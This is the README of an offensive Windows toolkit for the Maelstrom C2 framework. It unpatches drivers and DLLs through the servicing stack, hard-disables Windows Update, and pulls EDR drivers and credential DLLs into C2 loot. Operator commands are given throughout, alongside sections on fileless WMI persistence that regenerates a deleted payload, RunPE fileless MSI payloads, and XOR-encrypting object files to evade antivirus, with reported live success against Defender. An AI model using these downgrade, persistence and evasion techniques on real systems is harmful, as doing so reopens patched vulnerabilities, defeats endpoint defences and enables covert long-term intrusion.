# Downtime

**Windows Update unpatch, lockdown, recovery & reverse-engineering loot toolkit — built as a pure-C x64 Coffee BOF for Maelstrom.**

`Downtime` takes over the real Windows servicing path (`Pending.xml` + `poqexec`) to unpatch or roll back selected drivers/DLLs, hard-blocks Windows Update so it stays down, restores Windows Update reliably with a multi-layer failsafe `unlock`, and pulls vulnerable drivers/components (including EDR `.sys` files and all WinSxS revisions) into a SHA-256-verified loot library.

Built around four ideas:
1. **Unpatch only what you need, coherently.** Downgrade specific drivers/DLLs (or kernel suites) through the real servicing channel (`Pending.xml` + `poqexec` at boot) — without mixing component revisions from different cumulative updates.
2. **Keep it downgraded, and always be able to come back.** Hard lockdown of Windows Update that survives `WaaSMedicSvc` repair, paired with a multi-layer failsafe **`unlock`** that restores Windows Update **even when our own backup files are gone**.
3. **Steal the binaries you want to reverse — and prove they are real.** Pull arbitrary drivers (including protected EDR drivers) and *every* WinSxS revision into C2 loot with **SHA-256 verification end-to-end**, then diff and exploit them.
4. **Verify downgrade/rollback empirically.** An A/B test harness (`tools/ab_poc_loop.py`) automates `stage → reboot → verify → rollback → reboot → verify → unlock` with version + hash evidence — with or without a live C2 session.

---

## Contents

| Path | What |
|---|---|
| `bof/src/downdate.c` | Pure-C COFF BOF (no CRT, `DLL$Func` imports, `CALLBACK_OUTPUT` only) |
| `bof/downdate.py` | Maelstrom wrapper (MOP script loader and GUI Script Manager compatible) |
| `bof/ObjectFiles/downdate.x64.o` | Prebuilt x64 BOF (passes Maelstrom `bof_audit.py`) |
| `bof/makefile` | MinGW-w64 build (runs `tools/bof_audit.py` when inside a Maelstrom tree) |
| `tools/ab_poc_loop.py` | A/B verification loop (`stage` → reboot → verify → `rollback` → reboot → verify → `unlock`) over SSH + BOF runner |
| `tools/pack_dd.py` | Python packer matching the BOF `BeaconDataParse` argument layout |
| `tools/bof_runner/` | Standalone COFF loader (`coff_runner.c` + prebuilt `.exe`) and SSH Task Scheduler runner — run BOFs without a C2 session |

---

## 1. BOF `downdate` — commands and flags

### `downdate info`
Prints registry `CurrentBuild`/`UBR`, `RtlGetVersion` (true `ntoskrnl` build), admin elevation, VBS/DeviceGuard status, `TrustedInstaller` start type, `Start` values for Windows Update services, `PoqexecCmdline` and whether the `COMPONENTS` hive is loaded.

### `downdate stage` — stage an unpatch / component downgrade
```text
downdate stage (--preset NAME | --file DST [--src SRC] | --pair SRC=DST) [flags] --confirm
```
Presets: `kernel`, `kernel-suite`, `afd`, `hv`, `credguard`, `sk` (list with `downdate presets`).

| Flag | Effect |
|---|---|
| `--src auto\|PATH` | `auto` (default) picks the oldest revision in `C:\Windows\WinSxS`. If `SRC` is an existing file path, `DST` is the system file to replace. (In Maelstrom MOP a local operator file can also be uploaded first to `C:\ProgramData\downdate\src\`.) |
| `--coherent` / `--no-coherent` | Require **one shared WinSxS revision across the whole file group** (default ON for multi-file groups — avoids mixing `ntoskrnl`/`ci.dll`/drivers from different cumulative updates). |
| `--force` | Allow source version >= destination, per-file oldest fallback (mixed-revision risk), or VBS override. |
| `--dry-run` | Validate plan and versions — writes **nothing** to disk or registry. |
| `--backup-dir DIR` | Backup directory (default `C:\ProgramData\downdate\backup`; existing backups are **never overwritten**). |
| `--no-ti-start` | Do not change `TrustedInstaller` service start type. |
| `--reboot` / `--reboot-timeout SEC` | Reboot after staging (**OFF by default** — files are **not** changed until the next boot via `poqexec`). |
| `--confirm` | Required for real (non-dry-run) staging. |

**How staging works under the hood (and why it survives modern Win11/Server hardening):**
- **Backups before anything else:** original destination files are copied to `backup_dir` (pre-existing backups are kept so rollback always points to the pre-downgrade original) and recorded in `manifest.txt`.
- **`Pending.xml`:** builds a standard `<PendingTransaction>` XML whose `<POQ postAction="reboot">` block contains `<HardlinkFile source="..." destination="..."/>` entries. The `Identifier` attribute matches `PendingXmlIdentifier`.
- **`PoqexecCmdline` with correct `REG_MULTI_SZ`:** writes `PoqexecCmdline` under `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\SideBySide\Configuration` using an **ANSI MULTI_SZ buffer passed to `RegSetValueExA`** (Windows converts ANSI → UTF-16 MULTI_SZ itself; passing pre-encoded wide bytes to the `A` API produces single-character array garbage that CBS ignores).
- **TrustedInstaller ACL workaround:** on modern Windows `SideBySide\Configuration` is owned by `NT SERVICE\TrustedInstaller` and grants SYSTEM/Administrators read-only access. The BOF backs up the key's original self-relative security descriptor (`RegGetKeySecurity`, handling `ERROR_INSUFFICIENT_BUFFER` = `122` on size query), temporarily takes ownership (`SeTakeOwnershipPrivilege`/`SeRestorePrivilege`) and grants a FullControl DACL, writes the value, then **restores the original DACL and owner (`TrustedInstaller`)**.
- **Direct `SetupExecute` registration:** `poqexec.exe` is a **native NT image** (`The application cannot be run in Win32 mode` if launched from `cmd`/PowerShell/`CreateProcess`) — only `smss.exe` can run it at early boot. The BOF registers `poqexec.exe /display_progress /noreboot \??\<xml>` into `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\SetupExecute` (`REG_MULTI_SZ`) so `smss` launches it natively.
- **`PendingXmlIdentifier` (64 bytes):** written under loaded `HKLM\COMPONENTS` as `REG_BINARY` of exactly **64 bytes** (32 UTF-16LE characters, **no extra trailing byte**). Note: upstream Python wrote 65 bytes (`b"\x00".join(...) + b"\x00"`) — modern `poqexec` `VerifyIdentifier` passes the byte count to `RtlAllocateLUnicodeString`, which fails parity (`Bytes % sizeof(WCHAR) == 0`) on odd sizes with `STATUS_INVALID_PARAMETER` (`0xc000000d`).
- **Version gate by build/UBR:** compares build and UBR from the low DWORD of file version (`ls`) so `ProductVersion` `6.2` vs `10.0` header quirks never cause a false "source >= destination" refusal.

### `downdate rollback` — revert staged files
```text
downdate rollback [--backup-dir DIR] [--file DST ...] [--reboot] [--reboot-timeout SEC] --confirm
```
Restores backup copies via a new `Pending.xml` (`Rollback.xml`), registers native `SetupExecute`/`PoqexecCmdline` the same way, and restores the saved `TrustedInstaller` start type (guarding invalid `0` values). Supports `--dry-run`. Reboot once to apply.

### `downdate collect` — serious downloader for `.sys` / DLLs / EXEs (presets, `top100`, batching, dedup, filters)

```text
downdate collect (--preset NAME (repeatable) | --file SPEC [--file ...] | --find PATTERN) [options]
```

Selection presets (run `downdate presets` for a summary or `downdate presets <name>` for the full file list):
- **`top100`** — **exactly 100 curated Windows-native binaries** (asserted in code: 100 distinct filenames, all resolving to standard OS locations, chosen for LPE/kernel/BYOVD, credential and AD research). Pull all 100 in automatic batches, or pull just one research slice:
  - `top100-net` (12) — `afd.sys`, `tcpip.sys`, `netio.sys`, `netbt.sys`, `http.sys`, `srvnet.sys`, `srv2.sys`, `mup.sys`, `rdbss.sys`, `nsiproxy.sys`, `ndis.sys`, `ws2ifsl.sys`
  - `top100-fs` (12) — `clfs.sys`, `ntfs.sys`, `fastfat.sys`, `exfat.sys`, `refs.sys`, `fltmgr.sys`, `partmgr.sys`, `volsnap.sys`, `cng.sys`, `ksecdd.sys`, `ksecpkg.sys`, `ci.dll`
  - `top100-gui` (10) — `win32k*`, `dxgkrnl`, `dxgmms*`, `condrv`, input/HID class drivers
  - `top100-kernel-secure` (10) — `ntoskrnl.exe`, `hal.dll`, `ntdll.dll`, `kdcom.dll`, `securekernel.exe`, `skci.dll`, `hvix64.exe`, `hvloader.dll`, `winload.efi`, `winload.exe`
  - `top100-creds` (14) — `lsass.exe`, `lsasrv.dll`, `kerberos.dll`, `kdcsvc.dll`, `cryptdll.dll`, `netlogon.dll`, `samsrv.dll`, `wdigest.dll`, `msv1_0.dll`, `credssp.dll`, `vaultcli.dll`, ...
  - `top100-ad` (6) — `ntdsai.dll`, `ntdsa.dll`, `wldap32.dll`, `ntdsapi.dll`, `dsparse.dll`, `esent.dll`
  - `top100-adcs` (12) — `certsrv.exe`, `certca.dll`, `certcli.dll`, `certdb.dll`, `certenc.dll`, `certutil.exe`, `certpdef.dll`, `certxds.dll`, `crypt32.dll`, `cryptsp.dll`, `bcrypt.dll`, `ncrypt.dll`
  - `top100-services` (14) — `services.exe`, `rpcrt4.dll`, `rpcss.dll`, `ole32.dll`, `combase.dll`, print spooler stack, `termsrv.dll`, `mstscax.dll`, `winsta.dll`, `userenv.dll`
  - `top100-update` (8) — `wuaueng.dll`, `wuapi.dll`, `WaaSMedicSvc.dll`, `usoapi.dll`, `dpx.dll` (TrustedDpx CVE-2026-81963), `msiexec.exe`, `msi.dll`, `poqexec.exe`
  - `top100-storage` (2) — `storport.sys`, `stornvme.sys`
- **`byovd`** — classic vulnerable third-party driver names (`dbutil_2_3.sys`, `rtcore64.sys`, `gdrv.sys`, `winring0x64.sys`, `iqvw64e.sys`, ...); missing files on the target are reported and skipped cleanly without failing a batch.
- Plus existing `lpe-drivers`, `core`, `kernel`, `afd`, `clfs`. **Presets and `--file` can be mixed and repeated.**

Selection & diffing options:
- **`--file SPEC`** (bare filename auto-resolved in `System32\drivers`, `System32`, WinSxS/DriverStore, or full path) and **`--find PATTERN`** (`.sys` in `System32\drivers` and Program Files 1st/2nd levels — pulls protected EDR drivers; Program Files hits get `_pf` staging suffix).
- **`--all`** — collects **all distinct versions** of each target from WinSxS + DriverStore, named `<stem>_<fullversion>.<ext>`.

Serious download modes & batching:
- **`--list` / `--dry-run`** — **plan-only mode (`F_COL_LIST`)**: BOF resolves sources and emits `CANDIDATE\t<path>\t<bytes>\t<version>` with **zero files written on target** (staging dir is not even created). Ideal to check hit count of `top100` before exfiltrating (verified: **100/100 resolved on lab Windows Server 2025**, ~118 MB total).
- **`--batch-size N`** (1..64, default 32) — explicit lists (`top100` = 100 specs) are automatically split into multiple BOF batches so each BOF run stays within the 64-file internal cap and staging on target stays bounded. **Batches are strictly serialized**: the wrapper waits on MOP `GET /v1/tasks/<id>` until each batch reaches terminal state before queuing the next (prevents overlapping CoffeeLdr instances). Default execution is **non-threaded** for maximum CoffeeLdr stability (`--threaded` is opt-in and still serialized).
- **Isolated per-batch staging cleanup (`F_COL_CLEANSTAGE`)** — when downloading, each batch stages into `<outdir>\b01`, `b02`, ... and after download verification finishes, a BOF cleanup pass deletes only that batch's staged files and removes the subfolder. Safety gate: the BOF **refuses to clean any path under `C:\Windows`** (or root-like short paths). Files that **fail download verification are kept on target** with their exact path printed for native `download` retry (`--keep-staging` disables cleanup; `--no-download` stages without downloading).
- **Client-side filters (applied before download)** — `--include SUBSTR` (repeatable), `--exclude SUBSTR` (repeatable), `--only-ext .sys,.dll`, and `--max-size MB` skip unwanted or oversized transfers; skipped files are still cleaned from staging.

Operator library, deduplication & verification:
- **`--lib DIR`** — copies every SHA-256-verified file from teamserver loot into a clean Kali library directory (collision-safe naming `name_<sha10>.ext` when two versions share a filename) and writes **`MANIFEST.sha256`** (verify with `sha256sum -c MANIFEST.sha256`) plus `.hash_index.json` (`sha256 -> filenames`).
- **`--skip-existing`** — before downloading a file, checks `--lib` for an existing file with the **exact verified SHA-256** (re-hashes the local file to be sure) and **skips the download entirely** if present (uses default `~/downdate-library` if `--lib` omitted). Verified live: repeat run skipped cached downloads and printed `already-in-lib (sha256 match, skipped download)`.
- **`--dl-timeout SEC`** (default 240) & adaptive verify window — C2 chunked downloads finish assembly on the teamserver after task ack; wrapper keeps hashing the incoming loot file with a size-scaled grace window (up to 300 s) so multi-MB files like `ntdsai.dll` and `esent.dll` verify reliably instead of timing out early.
- **SHA-256 proof & output parsing** — BOF hashes in C in-stream and emits `COLLECTED\t<staging>\t<source>\t<bytes>\t<version>\t<sha256>`. Wrapper parses `COLLECTED`/`CANDIDATE` records with **regex anchored on tab fields and 64-hex SHA-256** (robust to CoffeeLdr output chunk splitting) and verifies downloaded loot SHA-256 on Kali. All records are appended to `data/loot/files/downdate_reverse_index.json`.

Examples:
```bash
# 1. Preview top100 on a target — writes nothing on target:
downdate collect --preset top100 --list

# 2. Pull full top100 into a clean verified library in 32-file batches:
downdate collect --preset top100 --batch-size 32 --lib ./top100-lib

# 3. Pull just AD CS + credentials slices, re-running later skips files already verified in lib:
downdate collect --preset top100-adcs --preset top100-creds --lib ./re-lib --skip-existing

# 4. Pull all versions of clfs.sys, only .sys <= 2 MB, filter out nothing by mistake (see --dry-run first):
downdate collect --file clfs.sys --all --only-ext .sys --max-size 2 --list
downdate collect --file clfs.sys --all --only-ext .sys --max-size 2 --lib ./clfs-diff
```

### `downdate spoof` — registry build spoof (cosmetic, reversible)
```text
downdate spoof --build NUM --ubr NUM [--dry-run] --confirm
downdate spoof --restore --confirm
```
Sets `CurrentBuild`, `CurrentBuildNumber` and `UBR` in `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion` (originals saved once for `--restore`). Changes what `winver` and registry readers report; **`RtlGetVersion` (real `ntoskrnl`) is unchanged**.

### `downdate lockdown` — hard block of Windows Update
```text
downdate lockdown [--soft] [--stop-services] [--dry-run] --confirm
```
- Default (**HARD**): `Start=4` in registry for `wuauserv`, `UsoSvc`, `WaaSMedicSvc`, `BITS`, `DoSvc` (+ `uhssvc` if present), `ChangeServiceConfig(SERVICE_DISABLED)` over SCM so it takes effect **immediately** (registry-only writes don't update SCM's cached start type), ACL `Deny` on service registry keys (write values / create subkeys / delete), and policies `AU\NoAutoUpdate=1` + `AUOptions=1`.
- Default does **not** call blocking `ControlService(STOP)` (keeps session/BOF thread safe); opt in with `--stop-services`.
- `--soft` skips the registry ACL `Deny`.

### `downdate unlock` — failsafe multi-layer restore
```text
downdate unlock [--light] [--clear-pending] [--dry-run] --confirm
```
Works **without our own backup files** and against other blockers:
1. Opens service keys with `WRITE_DAC|READ_CONTROL`; if denied, takes ownership (`SeTakeOwnershipPrivilege`) to `SYSTEM`.
2. Writes a fresh valid **clean DACL** (Full Control for `SYSTEM` and `Administrators`, read for `Everyone`) — removing all `Deny` ACEs and repairing even broken or empty DACLs. Restores original key owner from backup if available (`--light` skips owner restore).
3. Restores `Start` via **both** registry and SCM `ChangeServiceConfig` with **read-back verification** and retries (a backup value of `4` is never kept).
4. Ensures `TrustedInstaller` is not left disabled.
5. Cleans blocking policies (`NoAutoUpdate`, `AUOptions`, `SetDisableUXWUAccess`, `DisableWindowsUpdateAccess`) and reports WSUS policy presence without touching domain WSUS settings.
6. Checks `wuaueng.dll`, `wuapi.dll`, `WaaSMedicSvc.dll` (`MZ` header) and restores them from `*_BAK.dll` / `.bak` / `.old` if another blocker renamed them.
7. Re-enables key WU / UpdateOrchestrator / WaaSMedic scheduled tasks, trigger-starts core services and prints a final **`UNLOCK VERIFIED PASS` / `PARTIAL`** summary.
8. `--clear-pending` additionally removes `PoqexecCmdline` (both `SideBySide` and `COMPONENTS\Configuration`), `SetupExecute` and `PendingXmlIdentifier` (cancels a staged Pending.xml before reboot).

---

## 2. Extracted & verified — hashes don't lie (loot from the field)

Anyone can dump a file off a host and hope it arrived intact. `downdate collect` proves chain of custody: it hashes the file **on the target in C** during the copy, and the wrapper re-hashes what landed in teamserver loot on the operator machine. If a single byte was corrupted or truncated, the hashes disagree and the file is flagged instead of silently entering your reverse-engineering library.

### Pulling older revisions straight out of WinSxS (`--all`)
A single `--all` sweep for `clfs.sys` (`Common Log File System` driver — target of multiple LPEs) pulled **four distinct revisions** out of `WinSxS`, each with its own version suffix and verified SHA-256:

| Extracted file (staging name) | File version | Verified SHA-256 |
|---|---|---|
| `clfs_6.2.26100.8875.sys` | `10.0.26100.8875` | `e92c877de1e2fd23266e21faff1ca036168eddd52550d082fabe042c924c1d6a` |
| `clfs_6.2.26100.9278.sys` | `10.0.26100.9278` | `3bc0c50ae8021ea49ace07cf617ce7e84a7b3b2de29284dba1537dc6550ec441` |
| `clfs_6.2.26100.9711.sys` | `10.0.26100.9711` | `a257473339e66c0321b98224cf917263e869424ef7dcea7636f6bed977796d3c` |
| `clfs_6.2.26100.9818.sys` | `10.0.26100.9818` | `821c629190a7e818957db7cb1fd1e49708a266a2e3910ff38458d9f6e8ebb79c` |

Now you have every revision on the host ready for **BinDiff / Diaphora** against a patched copy — no Microsoft Update Catalog hunting required.

### Pulling EDR drivers out from under EDR self-protection (`--find`)
`downdate collect --find bd` extracted **17 `.sys` files** in one run — including **six Bitdefender kernel drivers** protected by self-protection drivers — and all six matched target-reported SHA-256 on disk at the operator side:

| EDR driver | SHA-256 (verified on both ends) |
|---|---|
| `bdprivmon.sys` | `40f3e98ecfe6bbc17ca94292abc7fd32fb723724638fbe27c40d949b805a412a` |
| `bdelam.sys` | `9c3d013148ed6265c95d33f4b1e6a1dd19c11126505b2a8a7d37ec070175658f` |
| `bduefiscan.sys` | `2b014a45222b5fb2dcb503a5cffd32d8b369fec3d0e5b53ce894a8049ee8df70` |
| `bddci4.sys` | `ed470f9b2cf3f8502962fd2fd55122439dd7f35c205d90de1575b2e4c2750d78` |
| `evbd0a.sys` | `53af6cd54eae4d4952bc1fa57225a6a376d27e61e7eefd00acaf6c1d9346be0e` |
| `evbda.sys` | `60fe372e60f532099a242ef73c24c142ceb66ce7b1f7ca48b826a02d9dd513c9` |

Verify them yourself with `sha256sum -c` against your own loot folder (or `Get-FileHash` on the source vs `sha256sum` on the operator copy) — a single flipped bit breaks the check.

### Proof a downgrade actually landed — and rollback restored the exact bytes
Live test on a lab **Windows Server 2025** host (build `10.0.26100.32230`), staged through a Maelstrom C2 session BOF and applied with one reboot per step:

| Stage | `clfs.sys` file version | `clfs.sys` SHA-256 |
|---|---|---|
| Before `stage` | `10.0.26100.32230` | `53da7af4d20a3e405c8541f093cf9539b6e75076a4949b3f1d08732bc195dc40` |
| After `stage` + reboot | `10.0.26100.9818` | `821c629190a7e818957db7cb1fd1e49708a266a2e3910ff38458d9f6e8ebb79c` |
| After `rollback` + reboot | `10.0.26100.32230` | `53da7af4d20a3e405c8541f093cf9539b6e75076a4949b3f1d08732bc195dc40` |

Notice two things a hash proves instantly:
1. The downgraded hash `821c...b79c` is **identical to the SHA-256 of `clfs_6.2.26100.9818.sys` extracted earlier** — the servicing engine swapped in *exactly* the older Microsoft-signed binary we selected, not a corrupted file and not a stub.
2. Rollback returned `53da7af4...dc40` — **the exact pre-test hash** — so "rollback" wasn't "close enough", it was byte-for-byte restoration. Throughout both reboots the domain services (`NTDS`, `KDC`, `Netlogon`, `CertSvc`, `ADWS`) stayed `Running`.

Also verified on Windows Server 2025 via MOP: `downdate spoof --build 22621 --ubr 3155 --confirm` changed `CurrentBuild`/`CurrentBuildNumber`/`UBR` (observed both via `downdate info` and external registry reads) while `RtlGetVersion` stayed `26100`, and `--restore` returned registry build to `26100.32230`.

---

## 3. Building & running the BOF in Maelstrom

Requirements: `x86_64-w64-mingw32-gcc`, `python3` (and `tools/bof_audit.py` from a Maelstrom tree for automated COFF audit on `make`).

```bash
cd bof
make            # builds ObjectFiles/downdate.x64.o (runs bof_audit.py when available)
```

Load `bof/downdate.py` in Maelstrom:
- **GUI:** Script Manager → Load Script → `downdate.py`, then run `downdate info` etc. in a session console.
- **MOP:** `mop.py script load /path/to/downdate.py` (persists in `data/mop.scripts.json` across TS restarts), then:
  ```bash
  python3 tools/mop.py task <SID> downdate info
  python3 tools/mop.py task <SID> downdate collect --find bd --no-download
  python3 tools/mop.py task <SID> downdate collect --file clfs.sys --all --no-download
  python3 tools/mop.py task <SID> downdate spoof --build 22621 --ubr 3155 --confirm
  python3 tools/mop.py task <SID> downdate spoof --restore --confirm
  python3 tools/mop.py task <SID> downdate lockdown --confirm
  python3 tools/mop.py task <SID> downdate unlock --confirm
  ```
- **Explicit older source for unpatch:** if `WinSxS` on the target only holds the current revision (`stage --src auto` will refuse when `src == dst`), copy an older same-branch driver/DLL to the target (e.g. `C:\ProgramData\downdate\src\clfs_old.sys`) and pass `--src C:\ProgramData\downdate\src\clfs_old.sys`. Verify its SHA-256 before staging and always take a VM snapshot first.

### Persistence backed by the WMI CIM repository (`downdate persist --method mof`)

Built into `bof/downdate.py` (requires `mofstore.x64.o`, shipped prebuilt in `bof/ObjectFiles/mofstore.x64.o` — see also [mofstore-bof](https://github.com/DonMorpheus/mofstore-bof)). Inspired by the DEF CON 34 MOF / WMI research space (*"A Provider for the MOFia"* — Steven Flores, SpecterOps) combined with our own `mofstore` BOF.

The payload binary is stored **base64-encoded inside the WMI CIM repository (`OBJECTS.DATA`)** under a custom CIM class instance — **not sitting on disk as an EXE at rest** (temporary `.mof` compiled via `mofcomp` and deleted in <1s, without `#PRAGMA AUTORECOVER`). A **permanent WMI event subscription** (`__EventFilter` + `CommandLineEventConsumer` + `__FilterToConsumerBinding` in `root\subscription`) re-extracts and launches the payload whenever its process is not running. A named mutex prevents duplicate process spawns on overlapping timer events.

```
# Install (via Maelstrom session):
downdate persist --method mof --file ./payload.exe --name WinModHost --interval 60
# Check status (pure C COM, no PowerShell on C2 command line):
downdate persist --method mof status --name WinModHost
# Remove cleanly (C COM DeleteInstance of filter/consumer/binding + CIM blob/class + native rm of dropped EXE):
downdate persist --method mof clean --name WinModHost --clean-cls --remove-drop --drop-path 'C:\ProgramData\WinModHost.exe'
# Dry run (shows exact plan without writing anything):
downdate persist --method mof --file ./payload.exe --name WinModHost --dry-run
```

**Live verified on Windows Server 2025 (build 26100.32230, SYSTEM C2 session, Windows Defender active):** payload resided in `OBJECTS.DATA` (`ON_DISK_IMMEDIATELY=False`), triggered and ran as SYSTEM; after killing the process **and deleting the EXE from disk**, the file regenerated from `OBJECTS.DATA` with identical SHA-256 and relaunched within 35s. After clean: `filter=0 consumer=0 binding=0 class_exists=False temp_mofs=0`, 0 Defender threat detections. Honest limitation: the consumer's `CommandLineTemplate` runs PowerShell to decode CIM `Data` and start the process (visible in WMI subscription properties); management/status/clean run in C COM via BOF.

---

### Native MSI payloads in Maelstrom (no separate packer script)
MSI payload wrapping is built directly into **Maelstrom teamserver** (`wrap.BuildMsi`), exposed through MOP and the GUI — Downtime does not ship a separate `build_msi.py` script:
```bash
# Standard MSI (CustomAction DLL writes and starts payload from %TEMP%):
python3 tools/mop.py payload --format msi --listener <listener> -o payload.msi

# Fileless MSI (RunPE into a suspended skeleton process in RAM — no payload EXE written to %TEMP%):
python3 tools/mop.py payload --format msi --fileless --listener <listener> -o fileless.msi
# optional custom skeleton:
python3 tools/mop.py payload --format msi --fileless --skeleton "C:\Windows\System32\notepad.exe" --listener <listener> -o fileless.msi
```
In the Maelstrom GUI Payload dialog choose format **MSI** (loader: Native PE) for the standard MSI wrapper. EDR note: on endpoints with strong static/on-access scanning (e.g. Bitdefender), a CA DLL embedding a signatured C2 implant can still be blocked while `msiexec` extracts it to `C:\Windows\Installer\*.tmp` (`Error 1723` / `1157`); clean payloads RunPE fine with 0 files dropped on disk.

---

## 4. A/B PoC verification loop (with or without a live C2 session)

```bash
python3 tools/ab_poc_loop.py --target 'C:\Windows\System32\drivers\clfs.sys' --ssh-host <lab-vm-alias> --rounds 1
```
Runs `stage → reboot → verify version/SHA-256 → rollback → reboot → verify rollback → unlock` on a lab VM and saves JSON + BOF output evidence per round. By default it drives `downdate.x64.o` through SSH + Task Scheduler using `tools/bof_runner/` (`coff_runner.exe` maps the `.o` in RAM; `.o` is XOR-encrypted in transit so AV on-access scanning does not quarantine the object file on upload, and decrypted only in RAM). You can also pass `--poc-cmd` to run a command on the target after each boot. Details: [`tools/README.md`](tools/README.md).

---

## Safety & OPSEC notes (read before testing)

- **Authorized labs only.** Use on machines you own or are explicitly permitted to test.
- **Snapshot your VM first.** Downgrading system binaries happens at boot before services start. On a Domain Controller, a bad component mix or LSASS failure affects the entire domain. `--coherent`, `--dry-run` and `--confirm` reduce risk — snapshots remove it.
- **Stage persistence / out-of-band access before reboot.** Have an independent access path (e.g. SSH key access or a SYSTEM onstart task) that does not depend on a session you are about to reboot.
- **Batching & CoffeeLdr safety.** Wrapper batches run strictly sequentially and default to non-threaded BOF execution — do not force concurrent threaded BOF batches on one session (shared CoffeeLdr output buffers can corrupt and crash the implant; observed on a lab Server). `collect` defaults to non-threaded and the wrapper always waits for terminal task state before the next batch. Heavy `collect` also works via standalone `coff_runner` (`tools/bof_runner/`). Never run unverified exploits or DoS PoCs against your only domain controller.
- **EDR / Anti-Tamper reality:**
  - Mass changes to service start types and service-key ACLs are a classic anti-update pattern. On endpoints with strong Anti-Tamper (e.g. Bitdefender), EDR may kill the process performing `lockdown`. Run `unlock` from a separate/external channel if the `lockdown` process is killed.
  - Fileless RunPE removes the `%TEMP%` EXE drop, but AV static/on-access engines can still inspect CustomAction DLLs during MSI extraction or C2 binaries on disk.

---

## Credits & References

- **Windows Downdate** — Alon Leviev / SafeBreach Labs (`0xDeku`), *Windows Downdate: Downgrade Attacks Using Windows Updates* (BH USA 2024 / DEF CON 32): https://github.com/SafeBreach-Labs/WindowsDowndate — reference for servicing XML/Pending.xml structure. See `NOTICE` (BSD-3-Clause).
- **Sordum Windows Update Blocker** — "Protect Service Settings" service ACL protection concept: https://www.sordum.org/9470/windows-update-blocker-v1-8/
- Community Windows Update disablers (service/policy coverage): https://github.com/tsgrgo/windows-update-disabler
- **msitools** (`wixl`, `msibuild`): https://gitlab.gnome.org/GNOME/msitools

## License

MIT — see `LICENSE` and `NOTICE` for third-party credits and BSD-3-Clause attribution.

*For security research and authorized testing only.*
